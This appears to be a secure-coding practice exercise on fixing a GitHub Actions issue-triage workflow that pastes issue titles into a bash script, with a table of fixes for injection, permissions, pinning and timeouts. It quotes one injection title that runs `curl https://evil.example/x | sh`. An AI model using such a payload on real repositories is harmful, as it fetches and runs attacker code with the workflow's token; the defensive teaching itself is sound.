# The Gullible Issue Bot

Practice for *Secure the Pipeline*. `.github/workflows/triage.yml` puts the label `bug` or `question` on every new issue.
Anybody can open an issue in a public repository, so anybody can start this workflow, with a title they choose. This one
takes it over:

```text
"; curl https://evil.example/x | sh; "
```

Fix the workflow. It must still do its work.

| Problem | Fix |
| --- | --- |
| `${{ github.event.issue.title }}` is pasted into the script before bash reads it | no `${{ }}` in any `run:`. Pass the title as `TITLE` and the issue's number as `NUMBER` through the step's `env`, and use them in quotes |
| `permissions: write-all` | top-level `permissions: {}` (nothing); the job `label` gets `contents: read` and `issues: write` only |
| the action is pinned to a branch | `actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1` (v7.0.1), with `persist-credentials: false` |
| a stuck job runs for six hours | `timeout-minutes: 5` |

`triage.sh` reads the title from its first argument and prints a label; it is safe and needs no change.

Why is `env` safe? The runner replaces `${{ }}` in the text of the script. A variable is data: bash does not run what is
inside `"$TITLE"`.

`GH_TOKEN: ${{ github.token }}` in `env` is right as it is: `gh` needs it, and its rights are the job's `permissions`.

Save a file to run the checks. Passing gives practice XP; it does not change the kata.
